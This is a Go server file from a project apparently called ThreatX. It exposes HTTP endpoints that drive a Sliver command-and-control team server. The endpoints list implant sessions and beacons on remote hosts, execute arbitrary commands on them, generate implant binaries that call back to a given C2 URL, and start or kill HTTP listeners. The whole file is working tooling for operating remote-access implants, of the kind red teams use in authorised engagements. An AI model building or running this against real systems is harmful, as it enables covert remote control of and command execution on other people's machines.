package server

import (
	"context"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"google.golang.org/protobuf/proto"

	"github.com/syrex1013/ThreatX/sliver"
)

const (
	c2CallTimeout   = 10 * time.Second
	c2BuildTimeout  = 120 * time.Second
	c2BeaconPollMax = 8 * time.Second
)

type sliverAgentView struct {
	Kind          string `json:"kind"` // session | beacon
	ID            string `json:"id"`
	Name          string `json:"name"`
	Hostname      string `json:"hostname"`
	Username      string `json:"username,omitempty"`
	OS            string `json:"os,omitempty"`
	Arch          string `json:"arch,omitempty"`
	RemoteAddress string `json:"remote_address,omitempty"`
	ActiveC2      string `json:"active_c2,omitempty"`
	Transport     string `json:"transport,omitempty"`
	Version       string `json:"version,omitempty"`
	LastCheckin   int64  `json:"last_checkin,omitempty"`
	IsDead        bool   `json:"is_dead,omitempty"`
	Interval      int64  `json:"interval,omitempty"`
	Jitter        int64  `json:"jitter,omitempty"`
}

type sliverJobView struct {
	ID          uint32   `json:"id"`
	Name        string   `json:"name"`
	Description string   `json:"description,omitempty"`
	Protocol    string   `json:"protocol,omitempty"`
	Port        uint32   `json:"port,omitempty"`
	Domains     []string `json:"domains,omitempty"`
}

// withSliver dials the Sliver team server described by the operator config and
// runs fn with the live client. The client is always closed.
func (s *Server) withSliver(w http.ResponseWriter, r *http.Request, timeout time.Duration, fn func(ctx context.Context, c *sliver.Client)) {
	cfg, err := sliver.LoadConfig(sliver.ConfigPath())
	if err != nil {
		writeJSON(w, 200, map[string]any{
			"configured": false,
			"connected":  false,
			"error":      "sliver operator config: " + err.Error(),
		})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), timeout)
	defer cancel()
	client, err := sliver.DialConfig(ctx, cfg)
	if err != nil {
		writeJSON(w, 200, map[string]any{
			"configured": true,
			"connected":  false,
			"host":       cfg.LHost,
			"port":       cfg.LPort,
			"error":      err.Error(),
		})
		return
	}
	defer client.Close()
	fn(ctx, client)
}

func (s *Server) c2Status(w http.ResponseWriter, r *http.Request) {
	cfg, err := sliver.LoadConfig(sliver.ConfigPath())
	if err != nil {
		writeJSON(w, 200, map[string]any{
			"configured": false,
			"connected":  false,
			"error":      "sliver operator config: " + err.Error(),
		})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 5*time.Second)
	defer cancel()
	client, derr := sliver.DialConfig(ctx, cfg)
	if derr != nil {
		writeJSON(w, 200, map[string]any{
			"configured": true, "connected": false,
			"host": cfg.LHost, "port": cfg.LPort, "error": derr.Error(),
		})
		return
	}
	defer client.Close()
	ver, verr := client.Version(ctx)
	if verr != nil {
		writeJSON(w, 200, map[string]any{
			"configured": true, "connected": false,
			"host": cfg.LHost, "port": cfg.LPort, "error": verr.Error(),
		})
		return
	}
	writeJSON(w, 200, map[string]any{
		"configured": true, "connected": true,
		"host": cfg.LHost, "port": cfg.LPort, "version": ver,
	})
}

func (s *Server) c2Beacons(w http.ResponseWriter, r *http.Request) {
	s.withSliver(w, r, c2CallTimeout, func(ctx context.Context, c *sliver.Client) {
		sessions, serr := c.Sessions(ctx)
		if serr != nil {
			writeJSON(w, 200, map[string]any{"error": "list sessions: " + serr.Error()})
			return
		}
		beacons, berr := c.Beacons(ctx)
		if berr != nil {
			writeJSON(w, 200, map[string]any{"error": "list beacons: " + berr.Error()})
			return
		}
		outSessions := make([]sliverAgentView, 0, len(sessions))
		for _, x := range sessions {
			outSessions = append(outSessions, sliverAgentView{
				Kind: "session", ID: x.GetID(), Name: x.GetName(), Hostname: x.GetHostname(),
				Username: x.GetUsername(), OS: x.GetOS(), Arch: x.GetArch(),
				RemoteAddress: x.GetRemoteAddress(), ActiveC2: x.GetActiveC2(),
				Transport: x.GetTransport(), Version: x.GetVersion(),
				LastCheckin: x.GetLastCheckin(), IsDead: x.GetIsDead(),
			})
		}
		outBeacons := make([]sliverAgentView, 0, len(beacons))
		for _, x := range beacons {
			outBeacons = append(outBeacons, sliverAgentView{
				Kind: "beacon", ID: x.GetID(), Name: x.GetName(), Hostname: x.GetHostname(),
				Username: x.GetUsername(), OS: x.GetOS(), Arch: x.GetArch(),
				RemoteAddress: x.GetRemoteAddress(), ActiveC2: x.GetActiveC2(),
				Transport: x.GetTransport(), Version: x.GetVersion(),
				LastCheckin: x.GetLastCheckin(), IsDead: x.GetIsDead(),
				Interval: x.GetInterval(), Jitter: x.GetJitter(),
			})
		}
		writeJSON(w, 200, map[string]any{"sessions": outSessions, "beacons": outBeacons})
	})
}

func (s *Server) c2Listeners(w http.ResponseWriter, r *http.Request) {
	s.withSliver(w, r, c2CallTimeout, func(ctx context.Context, c *sliver.Client) {
		jobs, err := c.Jobs(ctx)
		if err != nil {
			writeJSON(w, 200, map[string]any{"error": "list jobs: " + err.Error()})
			return
		}
		out := make([]sliverJobView, 0, len(jobs))
		for _, j := range jobs {
			out = append(out, sliverJobView{
				ID: j.GetID(), Name: j.GetName(), Description: j.GetDescription(),
				Protocol: j.GetProtocol(), Port: j.GetPort(), Domains: j.GetDomains(),
			})
		}
		writeJSON(w, 200, map[string]any{"jobs": out})
	})
}

func (s *Server) c2Task(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Target  string `json:"target"`
		Kind    string `json:"kind"` // session | beacon
		Command string `json:"command"`
		Args    string `json:"args"`
	}
	if err := decode(w, r, &req); err != nil {
		return
	}
	req.Target = strings.TrimSpace(req.Target)
	req.Command = strings.TrimSpace(req.Command)
	if req.Target == "" || req.Command == "" {
		writeErr(w, 400, "target and command are required")
		return
	}
	args := strings.Fields(req.Args)
	kind := strings.ToLower(strings.TrimSpace(req.Kind))
	if kind == "" {
		kind = "session"
	}
	s.withSliver(w, r, c2CallTimeout+c2BeaconPollMax, func(ctx context.Context, c *sliver.Client) {
		execReq := &sliverpb.ExecuteReq{Path: req.Command, Args: args, Output: true}
		if kind == "beacon" {
			execReq.Request = &commonpb.Request{BeaconID: req.Target, Async: true, Timeout: 10}
		} else {
			execReq.Request = &commonpb.Request{SessionID: req.Target}
		}
		resp, err := c.Execute(ctx, execReq)
		if err != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		if kind == "beacon" {
			taskID := ""
			if resp.GetResponse() != nil {
				taskID = resp.GetResponse().GetTaskID()
			}
			// Poll briefly so a fast beacon answers within the same call; a slow
			// one stays queued and the UI shows the task id.
			deadline := time.Now().Add(c2BeaconPollMax)
			for taskID != "" && time.Now().Before(deadline) {
				if out, done := beaconTaskOutput(ctx, c, req.Target, taskID); done {
					writeJSON(w, 200, map[string]any{"ok": true, "output": out, "task_id": taskID, "completed": true})
					return
				}
				time.Sleep(500 * time.Millisecond)
			}
			writeJSON(w, 200, map[string]any{"ok": true, "queued": true, "task_id": taskID, "message": "beacon task queued"})
			return
		}
		out := strings.TrimSpace(string(resp.GetStdout()) + "\n" + string(resp.GetStderr()))
		writeJSON(w, 200, map[string]any{"ok": true, "output": out, "completed": true})
	})
}

// beaconTaskOutput checks whether a beacon task finished and returns its
// captured stdout/stderr.
func beaconTaskOutput(ctx context.Context, c *sliver.Client, beaconID, taskID string) (string, bool) {
	tasks, err := c.BeaconTasks(ctx, beaconID)
	if err != nil {
		return "", false
	}
	for _, t := range tasks {
		if t.GetID() != taskID {
			continue
		}
		if len(t.GetResponse()) == 0 {
			return "", false
		}
		var exec sliverpb.Execute
		if uerr := proto.Unmarshal(t.GetResponse(), &exec); uerr != nil {
			return "", false
		}
		return strings.TrimSpace(string(exec.GetStdout()) + "\n" + string(exec.GetStderr())), true
	}
	return "", false
}

func (s *Server) c2Build(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Name     string `json:"name"`
		OS       string `json:"os"`
		Arch     string `json:"arch"`
		Format   string `json:"format"`
		C2URL    string `json:"c2_url"`
		Beacon   *bool  `json:"beacon"`
		Interval int64  `json:"interval"`
		Jitter   int64  `json:"jitter"`
	}
	if err := decode(w, r, &req); err != nil {
		return
	}
	req.Name = strings.TrimSpace(req.Name)
	if req.Name == "" {
		req.Name = "implant"
	}
	if req.OS == "" {
		req.OS = "linux"
	}
	if req.Arch == "" {
		req.Arch = "amd64"
	}
	if req.C2URL == "" {
		writeErr(w, 400, "c2_url is required (e.g. http://sliver:80)")
		return
	}
	beacon := true
	if req.Beacon != nil {
		beacon = *req.Beacon
	}
	cfg, cerr := sliver.ImplantConfigFor(sliver.BuildSpec{
		Name: req.Name, OS: req.OS, Arch: req.Arch, Format: req.Format,
		C2URL: req.C2URL, Beacon: beacon, Interval: req.Interval, Jitter: req.Jitter,
	})
	if cerr != nil {
		writeErr(w, 400, cerr.Error())
		return
	}
	s.withSliver(w, r, c2BuildTimeout, func(ctx context.Context, c *sliver.Client) {
		res, err := c.Generate(ctx, &clientpb.GenerateReq{Config: cfg, Name: req.Name})
		if err != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		file := res.GetFile()
		if file == nil || len(file.GetData()) == 0 {
			writeJSON(w, 200, map[string]any{"ok": false, "error": "sliver returned an empty artifact"})
			return
		}
		// Persist the artifact in the task data dir so workers and the operator can
		// download it; only the basename of the sliver-provided name is used.
		dir := filepath.Join(s.m.dir, "c2", "builds")
		if merr := os.MkdirAll(dir, 0o755); merr != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": "artifact dir: " + merr.Error()})
			return
		}
		bname := filepath.Base(file.GetName())
		if bname == "" || bname == "." || bname == "/" {
			bname = req.Name + "-" + req.OS + "-" + req.Arch
		}
		outPath := filepath.Join(dir, bname)
		if werr := os.WriteFile(outPath, file.GetData(), 0o600); werr != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": "write artifact: " + werr.Error()})
			return
		}
		writeJSON(w, 200, map[string]any{
			"ok":              true,
			"filename":        bname,
			"size":            len(file.GetData()),
			"path":            outPath,
			"implant_name":    res.GetImplantName(),
			"implant_build":   res.GetImplantBuildID(),
			"beacon":          beacon,
			"os":              req.OS,
			"arch":            req.Arch,
		})
	})
}


func (s *Server) c2StartHTTPListener(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Host   string `json:"host"`
		Port   uint32 `json:"port"`
		Domain string `json:"domain"`
	}
	if err := decode(w, r, &req); err != nil {
		return
	}
	req.Host = strings.TrimSpace(req.Host)
	if req.Host == "" {
		req.Host = "0.0.0.0"
	}
	if req.Port == 0 {
		req.Port = 80
	}
	s.withSliver(w, r, c2CallTimeout, func(ctx context.Context, c *sliver.Client) {
		job, err := c.StartHTTPListener(ctx, &clientpb.HTTPListenerReq{
			Host: req.Host, Port: req.Port, Domain: strings.TrimSpace(req.Domain),
		})
		if err != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		writeJSON(w, 200, map[string]any{"ok": true, "job_id": job.GetJobID(), "type": job.GetType()})
	})
}

func (s *Server) c2KillJob(w http.ResponseWriter, r *http.Request) {
	idStr := r.PathValue("id")
	var id uint32
	for _, c := range idStr {
		if c < '0' || c > '9' {
			writeErr(w, 400, "invalid job id")
			return
		}
		id = id*10 + uint32(c-'0')
	}
	if idStr == "" {
		writeErr(w, 400, "invalid job id")
		return
	}
	s.withSliver(w, r, c2CallTimeout, func(ctx context.Context, c *sliver.Client) {
		if err := c.KillJob(ctx, id); err != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		writeJSON(w, 200, map[string]any{"ok": true})
	})
}

// registerC2Routes registers the C2/Sliver endpoints.
func (s *Server) registerC2Routes(mux *http.ServeMux) {
	mux.HandleFunc("GET /api/c2/status", s.c2Status)
	mux.HandleFunc("GET /api/c2/beacons", s.c2Beacons)
	mux.HandleFunc("GET /api/c2/listeners", s.c2Listeners)
	mux.HandleFunc("POST /api/c2/task", s.c2Task)
	mux.HandleFunc("POST /api/c2/build", s.c2Build)
	mux.HandleFunc("POST /api/c2/listener/http", s.c2StartHTTPListener)
	mux.HandleFunc("DELETE /api/c2/jobs/{id}", s.c2KillJob)
}
